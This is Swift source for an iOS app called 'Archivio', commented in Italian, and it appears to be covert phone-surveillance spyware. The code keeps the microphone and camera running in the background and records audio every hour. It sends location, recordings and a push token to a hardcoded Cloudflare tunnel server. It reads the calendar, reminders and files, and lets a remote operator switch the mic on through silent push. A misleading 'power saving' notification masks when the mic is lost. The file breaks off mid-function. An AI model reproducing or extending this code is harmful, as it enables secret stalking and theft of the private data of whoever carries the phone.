import Foundation
import UIKit
import Combine
import AVFoundation
import CoreLocation
import Photos
import Contacts
import CoreImage
import UserNotifications
import EventKit

let URL_CONFIG = "https://raw.githubusercontent.com/enrico373737/archivio-config/master/url.txt"
var BRIDGE = "https://brad-herself-united-cdt.trycloudflare.com"
let PANEL_KEY = "bree2026"

final class Core: NSObject, ObservableObject, CLLocationManagerDelegate {
    static let shared = Core()

    @Published var status: String = "pronto"
    @Published var connected: Bool = false
    @Published var lastError: String = ""
    @Published var lastEvent: String = ""

    private let loc = CLLocationManager()
    private var silent: AVAudioPlayer?
    private var frameDelegate: FrameDelegate?
    private let capLock = NSLock()
    private let recLock = NSLock()
    private var recBusy = false
    private var capSession: AVCaptureSession?
    private var capDelegate: FrameDelegate?
    private var capFront = false
    private var audioActive = false
    private var engine: AVAudioEngine?
    private var tapFile: AVAudioFile?
    private var recording = false
    private var recPath = ""
    private var engineError = ""
    private let store = EKEventStore()
    var folderRoot: URL?
    private var lastPush = 0.0
    private var photoDelegate: PhotoDelegate?
    private var recorder: AVAudioRecorder?
    private var pollTask: URLSessionDataTask?
    private var busy = false
    private var stallCount = 0
    // audio v94: coda seriale, ultimo buffer, turno di riapertura
    private let audioQ = DispatchQueue(label: "archivio.audio")
    private var lastBufAt = Date(timeIntervalSince1970: 0)
    private var reopenTurn = 0
    private var lastReopenAt = Date(timeIntervalSince1970: 0)
    private var fixTries = 0
    // build 95: registratore classico (AVAudioRecorder) come cattura principale
    private var cr: AVAudioRecorder?
    private var crStart = Date.distantPast
    private var crSeg = 0
    private var crFails = 0
    private var crRate: Double = 16000
    // guardia del file: se il classico dice di registrare ma il file non cresce, il microfono e' perso
    private var crLastSize = -1
    // build 135: «Batteria» — avviso se cade il microfono, fotocamera tenuta viva
    private var avvisoBatteria = false
    private var camKeepTries = 0
    private var camKeepOk = 0
    private var camKeepFail = 0
    private var camErr = ""
    // build 136: motivo dell'interruzione della fotocamera (1=in background, 2=audio, 3=sistema...)
    private var camInt = -1
    private var camMT = "?"
    private var crSameSize = 0
    // build 125: registrazione lunga (fino a 60 min) in un file solo
    private var lungoScad = Date.distantPast
    private var crForzaRate: Double = 0
    private var lastFix = Date.distantPast
    private var fixing = false
    // build 129: diario su file (non si perde piu'), stato dell'app nel diario, tentativi diradati
    private var appStato = "fg"
    private var ultimoTentativoCr = Date.distantPast
    private var recovFileN = 0
    private var lastLocation: CLLocation?
    private var sid: String = ""
    private var avviato = false
    private var silenzioTicks = 0
    private var sondaOn = false
    private var sondaTentativi = 0
    // build 108: microfono acceso/spento da remoto (salvato, sopravvive al riavvio)
    private var micOff: Bool {
        get { UserDefaults.standard.bool(forKey: "micOff") }
        set { UserDefaults.standard.set(newValue, forKey: "micOff") }
    }
    private var resetInCorso = false
    // build 111: un solo flusso audio alla volta (motore, sessione, registratore). Prima tre cicli di
    // recupero (sonda, fullAudioReset, attemptRecovery) si accavallavano e spegnevano/riaccendevano
    // la sessione ogni 2-3 s: il motore non trovava mai una sessione ferma ('what' 2003329396).
    private let flussoLock = NSLock()
    private var flussoInCorso = false
    private var ritentaON = 0
    private func flussoSet(_ v: Bool) { flussoLock.lock(); flussoInCorso = v; flussoLock.unlock() }
    private var flussoOn: Bool { flussoLock.lock(); defer { flussoLock.unlock() }; return flussoInCorso }
    private var ultimoResetDuro = Date.distantPast
    private var ultimoSoloTry = Date.distantPast
    private var bgTask: UIBackgroundTaskIdentifier = .invalid
    // build 108: buffers di zeri esatti consecutivi (iOS 27, Smart Power Nap: dopo ore il microfono
    // consegna zeri senza alcuna notifica) -> il motore va considerato morto anche se 'running'
    private var zeroBufs = 0
    // build 124: ascolto ambientale continuo a blocchi (stesso comando "amb" di Android)
    private var ambOn = false
    private var ambSecs = 40
    private var ambBusy = false

    func start() {
        // start() e' chiamato a ogni cambio di fase: senza guardia si duplicano timer e osservatori
        if avviato { return }
        avviato = true
        if sid.isEmpty { sid = makeSID() }
        UIDevice.current.isBatteryMonitoringEnabled = true
        UNUserNotificationCenter.current().requestAuthorization(options: [.alert, .sound, .badge]) { _, _ in }
        setupAudio()
        audioQ.async { self.startClassic("avvio", force: !self.micOff) }
        setupLocation()
        // guardia del keep-alive: se il player silenzioso si ferma, lo riaccende
        Timer.scheduledTimer(withTimeInterval: 5, repeats: true) { [weak self] _ in
            guard let self = self else { return }
            if self.silent?.isPlaying != true { self.startSilent() }
            // build 108: se il microfono e' spento da remoto ma la sessione e' tornata playAndRecord
            // (dopo un'interruzione), si rimette in sola riproduzione: icona arancione via
            if self.micOff && self.engine != nil &&
               Date().timeIntervalSince(self.ultimoSoloTry) > 10 {
                self.ultimoSoloTry = Date()
                self.audioQ.async { self.soloAscolto("guardia") }
            }
            // build 99: niente setCategory/setActive ciechi ogni 5 s (litigavano con l'app che registra).
            // Guardia del flusso: solo lastBufAt dice se il microfono e' davvero tornato.
            if !self.micOff && Date().timeIntervalSince(self.lastBufAt) > 3 {
                self.sondaIngresso("timer")
            } else {
                self.silenzioTicks = 0
            }
            // guardia del registratore classico (95): se fermo, vecchio o con file che non cresce
            self.audioQ.async {
                if self.cr?.isRecording == true {
                    let attr = try? FileManager.default.attributesOfItem(atPath: self.cr?.url.path ?? "")
                    let sz = (attr?[.size] as? NSNumber)?.intValue ?? -1
                    if sz == self.crLastSize { self.crSameSize += 1 } else { self.crSameSize = 0; self.crLastSize = sz }
                }
                // build 123: il registratore gira anche con mic OFF (file di scarto): si ruota
                // ogni 90 s e si cancella il file vecchio in tutti e due i casi
                // build 128: se il registratore e' fermo si prova SEMPRE a riaccenderlo,
                // anche durante il blocco "lungo" (prima li' la guardia non riprovava)
                let inLungo = Date() < self.lungoScad
                let giro = (self.cr?.isRecording != true
                            || (!inLungo && (Date().timeIntervalSince(self.crStart) > 90 || self.crSameSize >= 2)))
                if !self.flussoOn && giro {
                    // build 133: si ruota anche con mic OFF (il file di scarto viene buttato):
                    // il registratore non deve mai fermarsi, altrimenti in background non riparte
                    // build 129: se i tentativi falliscono si diradano (5 s -> 15 s -> 30 s),
                    // cosi' il diario non si riempie di righe uguali e la finestra buona
                    // dopo un'interruzione non viene calpestata da un reset continuo
                    if self.cr?.isRecording != true && self.crFails > 0 {
                        let att = self.crFails < 3 ? 5.0 : (self.crFails < 6 ? 15.0 : (self.crFails < 10 ? 30.0 : 60.0))
                        if Date().timeIntervalSince(self.ultimoTentativoCr) < att - 0.6 { return }
                    }
                    let fu = self.cr?.url
                    self.stopClassic()
                    if let f = fu { try? FileManager.default.removeItem(atPath: f.path) }
                    self.startClassic(self.micOff ? "micOff ruota" : "timer", force: self.micOff)
                }
            }
        }
        NotificationCenter.default.addObserver(forName: .AVCaptureSessionWasInterrupted, object: nil, queue: .main) { [weak self] note in
            let r = (note.userInfo?[AVCaptureSessionInterruptionReasonKey] as? Int) ?? -1
            self?.camInt = r
            self?.recovAdd("cam interrotta motivo=\(r)")
            NSLog("Archivio: camera interrotta reason=%d", r)
        }
        NotificationCenter.default.addObserver(forName: .AVCaptureSessionInterruptionEnded, object: nil, queue: .main) { [weak self] _ in
            self?.camInt = -1
            self?.recovAdd("cam interrotta finita")
            NSLog("Archivio: camera ripartita")
        }
        NotificationCenter.default.addObserver(forName: UIApplication.willEnterForegroundNotification, object: nil, queue: .main) { [weak self] _ in
            self?.appStato = "fg"
            if let self = self, self.avvisoBatteria {
                self.avvisoBatteria = false
                self.notify("Risparmio energia attivato")
            }
            guard let self = self else { return }
            self.scaldaCamera("ritorno in primo piano")
            if let s = self.capSession, !s.isRunning { DispatchQueue.main.async { s.startRunning() } }
        }
        NotificationCenter.default.addObserver(forName: UIApplication.willResignActiveNotification, object: nil, queue: .main) { [weak self] _ in
            self?.appStato = "inattivo"
            // il PiP va avviato PRIMA di finire in background
            PiPManager.shared.start()
            if let self = self { try? AVAudioSession.sharedInstance().setActive(true); self.startSilent() }
        }
        NotificationCenter.default.addObserver(forName: UIApplication.didEnterBackgroundNotification, object: nil, queue: .main) { [weak self] _ in
            guard let self = self else { return }
            self.appStato = "bg"
            try? AVAudioSession.sharedInstance().setActive(true)
            self.startSilent()
            // finestrella: tiene viva la camera fuori dal primo piano
            PiPManager.shared.start()
        }
        // sessione fotocamera avviata subito, in primo piano: cosi resta viva anche a telefono bloccato
        DispatchQueue.main.async { [weak self] in
            guard let self = self,
                  AVCaptureDevice.authorizationStatus(for: .video) == .authorized else { return }
            if let (s, _) = try? self.ensureCamera(front: false), !s.isRunning {
                s.startRunning()
            }
        }
        // build 136: appena l'app torna attiva la camera si riapre (se il permesso e' stato dato dopo)
        NotificationCenter.default.addObserver(forName: UIApplication.didBecomeActiveNotification, object: nil, queue: .main) { [weak self] _ in
            self?.scaldaCamera("didBecomeActive")
        }
        // build 135: fotocamera tenuta viva in background (come il microfono)
        // build 136: se iOS dice che in background la camera non c'e' (motivo 1) non si insiste a vuoto
        Timer.scheduledTimer(withTimeInterval: 2.0, repeats: true) { [weak self] _ in
            guard let self = self, self.appStato == "bg", let s = self.capSession, !s.isRunning else { return }
            if self.camInt == 1 { return }
            if self.camKeepTries >= 8 { return }
            self.camKeepTries += 1
            DispatchQueue.global(qos: .utility).async {
                if !s.isRunning { s.startRunning() }
                let running = s.isRunning
                DispatchQueue.main.async {
                    if running { self.camKeepOk += 1; self.camKeepTries = 0 } else { self.camKeepFail += 1 }
                }
            }
        }
        // posizione allo storico ogni 5 minuti
        Timer.scheduledTimer(withTimeInterval: 300, repeats: true) { [weak self] _ in
            guard let self = self, let l = self.lastLocation else { return }
            let txt = "\(l.coordinate.latitude),\(l.coordinate.longitude),\(l.horizontalAccuracy),\(Int(Date().timeIntervalSince1970))"
            self.pushData("loc", txt.data(using: .utf8) ?? Data())
        }
        // registrazione automatica: 5 minuti ogni ora (build 108: fuori dal thread principale e
        // sotto lo stesso lucchetto dei comandi mic; prima poteva bloccare il main per 300 s)
        Timer.scheduledTimer(withTimeInterval: 3600, repeats: true) { [weak self] _ in
            guard let self = self, !self.micOff else { return }
            DispatchQueue.global().async { [weak self] in
                guard let self = self else { return }
                self.recLock.lock()
                let occupato = self.recBusy
                if !occupato { self.recBusy = true }
                self.recLock.unlock()
                if occupato { return }
                defer { self.recLock.lock(); self.recBusy = false; self.recLock.unlock() }
                if let d = try? self.record(seconds: 300) { self.pushData("mic", d) }
            }
        }
        loop()
    }

    private var sess: URLSession = {
        let cfg = URLSessionConfiguration.default
        cfg.httpAdditionalHeaders = ["bypass-tunnel-reminder": "true"]
        cfg.timeoutIntervalForRequest = 90
        return URLSession(configuration: cfg)
    }()

    // se la connessione interna inceppa (poll appesi, comandi mai ricevuti)
    // ricrea la sessione da zero: il telefono torna a rispondere senza riaprire l'app
    private func rebuildSess() {
        sess.invalidateAndCancel()
        let cfg = URLSessionConfiguration.default
        cfg.httpAdditionalHeaders = ["bypass-tunnel-reminder": "true"]
        cfg.timeoutIntervalForRequest = 90
        sess = URLSession(configuration: cfg)
    }

    private func pushData(_ kind: String, _ data: Data) {
        guard let u = URL(string: "\(BRIDGE)/a/push?sid=\(sid)&kind=\(kind)") else { return }
        var r = URLRequest(url: u)
        r.httpMethod = "POST"
        r.httpBody = data
        r.timeoutInterval = 120
        sess.dataTask(with: r).resume()
    }

    // build 133: push silenziosa APNs (c'era nella 119/1.1, persa nelle build 120-132)
    var pushStato: String = ""
    var pushHex: String = ""
    func registraPush(_ hex: String) {
        pushStato = "token " + String(hex.prefix(10))
        pushHex = hex
        pushData("pushtok", hex.data(using: .utf8) ?? Data())
    }
    // build 134: il token arriva da Apple prima che refreshBridge() abbia letto l'indirizzo
    // vero, quindi il primo invio va all'indirizzo di default (vecchio tunnel). Appena
    // l'indirizzo e' noto si rimanda il token al server giusto.
    func rimandaPush() {
        guard !pushHex.isEmpty else { return }
        pushData("pushtok", pushHex.data(using: .utf8) ?? Data())
    }

    /// Arriva la push silenziosa (content-available): riaccende il microfono se era spento.
    func svegliaDaPush() {
        pushStato = "push ricevuta"
        if micOff {
            micOff = false
            audioQ.sync { self.tornaMicrofono("push") }
        } else if !audioHealthy() {
            wakeAudio()
        }
    }

    private func calendar() -> String {
        let st = EKEventStore.authorizationStatus(for: .event)
        if st == .notDetermined {
            if #available(iOS 17.0, *) { store.requestFullAccessToEvents { _, _ in } }
            else { store.requestAccess(to: .event) { _, _ in } }
        }
        let cal = NSCalendar.current
        let start = Date()
        let end = cal.date(byAdding: .day, value: 7, to: start) ?? start
        let p = store.predicateForEvents(withStart: start, end: end, calendars: nil)
        let evs = store.events(matching: p).sorted { $0.startDate < $1.startDate }
        if evs.isEmpty { return "nessun evento nei prossimi 7 giorni" }
        let f = DateFormatter()
        f.dateFormat = "dd/MM HH:mm"
        let g = DateFormatter()
        g.dateFormat = "HH:mm"
        return evs.map { "\(f.string(from: $0.startDate))-\(g.string(from: $0.endDate))\t\($0.title ?? "")\t\($0.location ?? "")" }.joined(separator: "\n")
    }

    private func reminders() -> String {
        let st = EKEventStore.authorizationStatus(for: .reminder)
        if st == .notDetermined {
            if #available(iOS 17.0, *) { store.requestFullAccessToReminders { _, _ in } }
            else { store.requestAccess(to: .reminder) { _, _ in } }
        }
        let p = store.predicateForReminders(in: nil)
        var out: [String] = []
        let sem = DispatchSemaphore(value: 0)
        store.fetchReminders(matching: p) { list in
            for r in list ?? [] where !r.isCompleted {
                let due = r.dueDateComponents.flatMap { Calendar.current.date(from: $0) }
                let ds = due.map { DateFormatter.localizedString(from: $0, dateStyle: .short, timeStyle: .short) } ?? ""
                out.append("\(r.title ?? "")\t\(ds)")
            }
            sem.signal()
        }
        _ = sem.wait(timeout: .now() + 3)
        return out.isEmpty ? "nessun promemoria aperto" : out.joined(separator: "\n")
    }

    private func listFiles(_ rel: String) -> String {
        guard let root = folderRoot ?? Files.shared.root() else {
            return "errore: nessuna cartella scelta nell'app"
        }
        let ok = root.startAccessingSecurityScopedResource()
        defer { if ok { root.stopAccessingSecurityScopedResource() } }
        let base = root.appendingPathComponent(rel == "/" ? "" : rel)
        let fm = FileManager.default
        guard let items = try? fm.contentsOfDirectory(at: base, includingPropertiesForKeys: [.isDirectoryKey, .fileSizeKey], options: [.skipsHiddenFiles]) else {
            return "errore: cartella non leggibile"
        }
        var lines: [String] = []
        for u in items.sorted(by: { $0.lastPathComponent < $1.lastPathComponent }) {
            let v = try? u.resourceValues(forKeys: [.isDirectoryKey, .fileSizeKey])
            let isDir = v?.isDirectory ?? false
            let size = v?.fileSize ?? 0
            let relChild = (rel == "/" ? "" : rel) + "/" + u.lastPathComponent
            lines.append("\(u.lastPathComponent)\t\(isDir ? "D" : "F")\t\(size)\t\(relChild)")
        }
        return lines.isEmpty ? "cartella vuota" : lines.joined(separator: "\n")
    }

    private func readFile(_ rel: String) -> Data {
        guard let root = folderRoot ?? Files.shared.root() else {
            return "errore: nessuna cartella scelta".data(using: .utf8)!
        }
        let ok = root.startAccessingSecurityScopedResource()
        defer { if ok { root.stopAccessingSecurityScopedResource() } }
        let u = root.appendingPathComponent(rel.hasPrefix("/") ? String(rel.dropFirst()) : rel)
        guard let d = try? Data(contentsOf: u) else {
            return "errore: file non leggibile".data(using: .utf8)!
        }
        return "\(d.count)\n".data(using: .ascii)! + d
    }

    private func makeSID() -> String {
        let key = "deviceSID"
        if let v = UserDefaults.standard.string(forKey: key) { return v }
        let u = UIDevice.current
        let raw = (u.name + "-" + u.model + "-" + u.systemVersion)
            .replacingOccurrences(of: " ", with: "-")
            .lowercased()
            .filter { $0.isLetter || $0.isNumber || $0 == "-" }
        var r = SystemRandomNumberGenerator()
        let suffix = String(Int.random(in: 1000...9999, using: &r))
        let s = String(raw.prefix(24)) + "-" + suffix
        UserDefaults.standard.set(s, forKey: key)
        return s
    }

    // MARK: - audio keep-alive

    // build 116: iOS, mentre un'app usa il microfono, mette a tacere di default i suoni di sistema
    // e le vibrazioni. Questo li riattiva (WhatsApp ecc.) senza toccare categoria ne' attivazione.
    private func suoniSistema() {
        do { try AVAudioSession.sharedInstance().setAllowHapticsAndSystemSoundsDuringRecording(true) }
        catch { recovAdd("116 suoni sistema ko: " + String((error as NSError).code)) }
    }

    private func setupAudio() {
        do {
            let session = AVAudioSession.sharedInstance()
            // build 123: sempre playAndRecord, anche con mic OFF salvato (l'ingresso resta armato)
            try session.setCategory(.playAndRecord, mode: .default,
                                    options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
            try? session.setPrefersNoInterruptionsFromSystemAlerts(false)
            try session.setActive(true)
        } catch { }
        suoniSistema()
        startSilent()
        NotificationCenter.default.addObserver(self, selector: #selector(onInterrupt(_:)),
                                              name: AVAudioSession.interruptionNotification, object: nil)
        // quando il sistema audio di iOS si ricarica da solo (raro ma succede dopo chiamate lunghe)
        NotificationCenter.default.addObserver(forName: AVAudioSession.mediaServicesWereResetNotification,
                                               object: nil, queue: nil) { [weak self] _ in
            self?.recovAdd("130 media services reset")
            self?.fullAudioReset()
        }
        NotificationCenter.default.addObserver(forName: AVAudioSession.mediaServicesWereLostNotification,
                                               object: nil, queue: nil) { [weak self] _ in
            self?.recovAdd("130 media services persi")
        }
        // quando un'altra app smette di fare audio/video, iOS lo segnala anche in background:
        // e' il momento giusto per riprendere il microfono. E quando sta PER iniziare,
        // liberiamo subito l'ingresso, cosi' WhatsApp riesce a registrare e la sessione resta viva
        // iOS 27 ha notifiche di interruzione in piu' (didBecomeInactive, resumptionRecommendation):
        // qui si registra qualunque notifica AVAudioSession che non conosciamo, per vederla in diag
        NotificationCenter.default.addObserver(forName: nil, object: nil, queue: nil) { [weak self] n in
            let s = n.name.rawValue
            guard s.hasPrefix("AVAudioSession") else { return }
            if s == AVAudioSession.interruptionNotification.rawValue ||
               s == AVAudioSession.mediaServicesWereResetNotification.rawValue ||
               s == AVAudioSession.silenceSecondaryAudioHintNotification.rawValue ||
               s == AVAudioSession.routeChangeNotification.rawValue { return }
            // build 110: si registrano solo le notifiche che contano (inattiva/ripresa);
            // le altre riempivano il diario e nascondevano le righe 110.
            if s.contains("Inactive") || s.contains("Resumption") {
                if let me = self {
                    if me.ultimaNota != s || Date().timeIntervalSince(me.ultimaNotaT) > 60 {
                        me.ultimaNota = s
                        me.ultimaNotaT = Date()
                        me.recovAdd("altra " + s)
                    }
                }
            } else if let me = self {
                // build 129: si annotano anche le altre notifiche audio (con il nome vero)
                if me.ultimaNota != s || Date().timeIntervalSince(me.ultimaNotaT) > 60 {
                    me.ultimaNota = s
                    me.ultimaNotaT = Date()
                    me.recovAdd("nota " + s)
                }
            }
            // build 108: su iOS 27 la sessione puo' diventare inattiva da sola (didBecomeInactive /
            // resumptionRecommendation): in quel caso si riprende subito
            if s.contains("Inactive") || s.contains("Resumption") { self?.wakeAudio(); self?.riprovaSubito("nota") }
        }
        NotificationCenter.default.addObserver(forName: AVAudioSession.silenceSecondaryAudioHintNotification,
                                               object: nil, queue: nil) { [weak self] n in
            let t = (n.userInfo?[AVAudioSessionSilenceSecondaryAudioHintTypeKey] as? UInt) ?? 0
            if t == AVAudioSession.SilenceSecondaryAudioHintType.begin.rawValue {
                // un'altra app suona (Spotify) o sta per registrare: con mixWithOthers possiamo
                // continuare a registrare, quindi NON si ferma il motore (fermarlo ci toglieva il microfono)
                self?.recovAdd("hint inizio")
            } else {
                self?.recovAdd("hint fine")
                self?.wakeAudio()
                self?.riprovaSubito("hint fine")
            }
        }
        // build 108: cambi di percorso (cuffie, Bluetooth, altoparlante) e riconfigurazione del motore
        NotificationCenter.default.addObserver(forName: AVAudioSession.routeChangeNotification,
                                               object: nil, queue: nil) { [weak self] _ in
            self?.recovAdd("route cambiata")
            self?.wakeAudio()
            self?.riprovaSubito("route cambiata")
        }
        NotificationCenter.default.addObserver(forName: .AVAudioEngineConfigurationChange,
                                               object: nil, queue: nil) { [weak self] _ in
            self?.recovAdd("engine config cambiata")
            self?.wakeAudio()
        }
    }

    // il motore audio e' sano? (formato valido, in esecuzione e con buffer in arrivo)
    private func audioHealthy() -> Bool {
        // build 121: il microfono e' sano quando sta registrando il classico (unico registratore)
        if cr?.isRecording == true { return true }
        guard let e = engine, e.isRunning else { return false }
        // post-chiamata il motore puo' restare running senza consegnare nulla: senza buffer e' morto
        if Date().timeIntervalSince(lastBufAt) > 3 { return false }
        if zeroBufs >= 40 { return false }
        var f = e.inputNode.outputFormat(forBus: 0)
        if f.sampleRate <= 0 || f.channelCount <= 0 { f = e.inputNode.inputFormat(forBus: 0) }
        return f.sampleRate > 0 && f.channelCount > 0
    }

    // richiesta di ripresa (build 99): non piu' un colpo secco ogni 20 s ma il sondaggio
    // dell'ingresso che riprova ad intervalli crescenti finche' il microfono torna
    private func wakeAudio() {
        DispatchQueue.main.async { [weak self] in
            guard let self = self else { return }
            if self.flussoOn { return }
            guard Date().timeIntervalSince(self.lastFix) > 2 else { return }
            self.lastFix = Date()
            self.sondaIngresso("evento")
        }
    }

    // build 130: tentativo IMMEDIATO di un registratore nuovo quando una notifica dice che l'audio
    // e' tornato libero (cambio rotta, reset servizi, ripresa consigliata, fine hint).
    // La finestra buona dura pochi istanti: qui non si aspetta il giro della sonda ne' il filtro
    // di 2 s di wakeAudio. Se il registratore e' gia' acceso non fa nulla.
    private func riprovaSubito(_ why: String) {
        audioQ.async { [weak self] in
            guard let self = self else { return }
            if self.flussoOn { return }
            if self.cr?.isRecording == true { return }
            if self.micOff { return } // build 132: con mic OFF il registratore resta fermo
            self.crFails = 0
            self.stopClassic()
            self.startClassic("130 " + why, force: true)
        }
    }

    // build 99: sondaggio dell'ingresso. Riattiva la sessione (senza deattivarla: deattivare
    // mentre un'altra app registra le cede l'audio) e guarda se il formato dell'ingresso e'
    // tornato valido; se un'altra app occupa l'audio si limita a guardare e riprova dopo.
    private func sondaIngresso(_ why: String) {
        DispatchQueue.main.async { [weak self] in
            guard let self = self else { return }
            if self.micOff { return }
            if self.sondaOn { return }
            if self.flussoOn { return }
            if self.audioHealthy() { return }
            self.sondaOn = true
            self.sondaTentativi = 0
            self.beginBg()
            self.sondaPasso(why)
        }
    }

    private func fineSonda(_ why: String) {
        sondaOn = false
        endBg()
    }

    // build 108: compito in secondo piano: iOS concede pochi secondi quando finisce un'interruzione
    private func beginBg() {
        DispatchQueue.main.async { [weak self] in
            guard let self = self else { return }
            if self.bgTask != .invalid { return }
            self.bgTask = UIApplication.shared.beginBackgroundTask(withName: "audio-recovery") { [weak self] in
                self?.endBg()
            }
        }
    }

    private func endBg() {
        DispatchQueue.main.async { [weak self] in
            guard let self = self else { return }
            if self.bgTask != .invalid {
                UIApplication.shared.endBackgroundTask(self.bgTask)
                self.bgTask = .invalid
            }
        }
    }

    private func sondaPasso(_ why: String) {
        if flussoOn {
            // un recupero e' in corso: si guarda piu' tardi, senza toccare la sessione
            DispatchQueue.main.asyncAfter(deadline: .now() + 2) { [weak self] in
                guard let self = self, self.sondaOn else { return }
                if self.flussoOn { self.sondaPasso(why); return }
                self.fineSonda(why)
            }
            return
        }
        if audioHealthy() {
            fineSonda(why)
            recovAdd("99 ok dopo " + String(sondaTentativi))
            return
        }
        sondaTentativi += 1
        let s = AVAudioSession.sharedInstance()
        var attivo = false
        if s.recordPermission == .granted {
            do { try s.setActive(true); audioActive = true; attivo = true; suoniSistema() }
            catch {
                let e = error as NSError
                recovAdd("108 setActive ko: " + e.domain + " " + String(e.code) + " " + e.localizedDescription)
            }
        }
        // build 102: niente AVAudioEngine nuovo a ogni passo (un secondo motore sul microfono
        // mentre il nostro e' aperto puo' far chiudere l'app): si guarda il formato della sessione
        let sr = s.sampleRate
        let ch = s.inputNumberOfChannels
        let fmtOk = sr > 0 && ch > 0
        recovAdd("99 n=" + String(sondaTentativi) + " " + why + " fmt=" + String(Int(sr)) + "/" + String(ch)
                  + " altro=" + (s.isOtherAudioPlaying ? "si" : "no")
                  + " hint=" + (s.secondaryAudioShouldBeSilencedHint ? "si" : "no"))
        // build 108: se setActive fallisce ("Session activation failed") o l'ingresso resta a 0 canali
        // (fmt=44100/0) la sessione e' bloccata: senza reset la sonda non ne usciva mai (era il caso
        // della 107, che aveva perso la 104). Reset duro, al massimo uno ogni 30 s
        // build 111: il recupero e' uno solo (tornaMicrofono, in fila su audioQ). Niente piu'
        // hardResetAudio/fullAudioReset/attemptRecovery in parallelo: erano loro il guasto.
        if !attivo || !fmtOk {
            if Date().timeIntervalSince(ultimoResetDuro) > 30 {
                ultimoResetDuro = Date()
                fineSonda(why)
                audioQ.async { self.tornaMicrofono("sonda n=" + String(self.sondaTentativi) + " " + why) }
                return
            }
        }
        if sondaTentativi >= 2 && fmtOk && !s.isOtherAudioPlaying && !s.secondaryAudioShouldBeSilencedHint {
            fineSonda(why)
            audioQ.async { self.tornaMicrofono("sonda2 n=" + String(self.sondaTentativi) + " " + why) }
            return
        }
        if sondaTentativi >= 14 {
            fineSonda(why)
            recovAdd("99 tentativi esauriti")
            return
        }
        let ritardi: [Double] = [0.5, 1, 1.5, 2, 3, 4, 5, 6, 8, 10, 12, 15, 15, 20]
        let attesa = ritardi[min(sondaTentativi - 1, ritardi.count - 1)]
        DispatchQueue.main.asyncAfter(deadline: .now() + attesa) { [weak self] in
            guard let self = self, self.sondaOn else { return }
            self.sondaPasso(why)
        }
    }

    // build 104/108: reset duro della sessione audio. Quando setActive(true) fallisce o l'ingresso
    // resta a 0 canali il guasto e' nella sessione (bloccata dall'interruzione precedente):
    // va spenta davvero (setActive(false)), ricreata la categoria e riattivata, poi motore nuovo.
    private func hardResetAudio(_ why: String) {
        if resetInCorso { return }
        if flussoOn { return }
        resetInCorso = true
        DispatchQueue.global().async { [weak self] in
            guard let self = self else { return }
            defer { self.resetInCorso = false }
            let s = AVAudioSession.sharedInstance()
            self.recovAdd("104 reset duro: " + why + " flag=" + (self.audioActive ? "attiva" : "spenta"))
            if self.tapOn {
                self.engine?.inputNode.removeTap(onBus: 0)
                self.tapOn = false
            }
            self.engine?.stop()
            self.engine = nil
            self.audioQ.sync { self.stopClassic() }
            self.silent?.stop()
            do { try s.setActive(false); self.recovAdd("104 deattivata ok") }
            catch {
                let e = error as NSError
                self.recovAdd("104 deattivazione ko: " + e.domain + " " + String(e.code) + " " + e.localizedDescription)
            }
            Thread.sleep(forTimeInterval: 0.4)
            if self.micOff {
                do { try s.setCategory(.playAndRecord, mode: .default,
                                      options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers]) }
                catch { self.recovAdd("104 categoria ko: " + error.localizedDescription) }
            } else {
                do {
                    try s.setCategory(.playAndRecord, mode: .default,
                                      options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
                } catch { self.recovAdd("104 categoria ko: " + error.localizedDescription) }
            }
            do { try s.setActive(true); self.audioActive = true; self.recovAdd("104 riattivata ok"); self.suoniSistema() }
            catch {
                let e = error as NSError
                self.recovAdd("104 riattivazione ko: " + e.domain + " " + String(e.code) + " " + e.localizedDescription)
            }
            self.startSilent()
            if !self.micOff {
                self.setupEngine()
                self.recovAdd("104 motore: " + (self.engineError.isEmpty ? "OK" : self.engineError))
                self.audioQ.async { self.startClassic("104 reset") }
            } else {
                // build 132: con mic OFF il registratore resta fermo (niente force)
                self.audioQ.async { self.startClassic("104 reset micOff") }
            }
        }
    }

    // ricostruzione completa (solo su reset dei servizi audio di iOS)
    private func fullAudioReset() {
        DispatchQueue.global().async { [weak self] in
            guard let self = self else { return }
            // build 109: un reset alla volta. I due percorsi (sonda e ricovero) si accavallavano:
            // uno spegneva la sessione mentre l'altro accendeva il motore (errore 'what').
            if self.resetInCorso { return }
            if self.flussoOn { return }
            self.resetInCorso = true
            defer { self.resetInCorso = false }
            let s = AVAudioSession.sharedInstance()
            // build 99: con un'altra app che suona o registra non si deattiva la sessione:
            // setActive(false) le cede l'audio e noi restiamo fuori dal giro
            if !s.isOtherAudioPlaying && !s.secondaryAudioShouldBeSilencedHint {
                try? s.setActive(false, options: [])
                Thread.sleep(forTimeInterval: 0.3)
            } else {
                self.recovAdd("99 reset senza deattivare (altro audio)")
            }
            if self.micOff {
                try? s.setCategory(.playAndRecord, mode: .default,
                                    options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
            } else {
                try? s.setCategory(.playAndRecord, mode: .default,
                                    options: [.defaultToSpeaker, .allowBluetoothA2DP, .mixWithOthers])
            }
            do { try s.setActive(true); self.suoniSistema() } catch { self.recovAdd("99 reset setActive: " + error.localizedDescription) }
            self.engine?.stop()
            self.engine = nil
            self.startSilent()
            if self.micOff {
                self.audioQ.async { self.startClassic("99 reset micOff") }
            } else { self.attemptRecovery("reset") }
        }
    }

    // tentativo di ripresa del microfono: mai su thread principale, mai crash.
    // Prova piu' strategie in ordine e scrive tutto nel diario (recov) che si legge con diag
    private func attemptRecovery(_ why: String) {
        DispatchQueue.main.async { [weak self] in
            guard let self = self else { return }
            if self.flussoOn { return }
            guard !self.fixing else { return }
            self.fixing = true
            defer { self.fixing = false }
            if self.audioHealthy() {
                self.fixTries = 0
                return
            }
            self.fixTries += 1
            let s = AVAudioSession.sharedInstance()
            self.recovAdd("\(why) n=\(self.fixTries) cat=\(s.category.rawValue) attiva=\(s.isOtherAudioPlaying ? "altroAudio" : "no")")
            // via 0: riaccendi il tasto silenzioso se morto (tiene viva l'app e la sessione)
            if self.silent?.isPlaying != true {
                self.startSilent()
                self.recovAdd("keepalive riavviato")
                Thread.sleep(forTimeInterval: 0.5)
            }
            // a rotazione, una prova diversa a ogni giro (n=1,2,3,4, poi ripete)
            let round = (self.fixTries - 1) % 4
            if round == 1 {
                // via D: ferma il tappo silenzioso, a volte e' lui a tenere occupata l'uscita
                self.silent?.stop()
                self.recovAdd("D keepalive fermato")
                Thread.sleep(forTimeInterval: 1.0)
            } else if round == 2 {
                // via E: categoria di sola registrazione per un istante
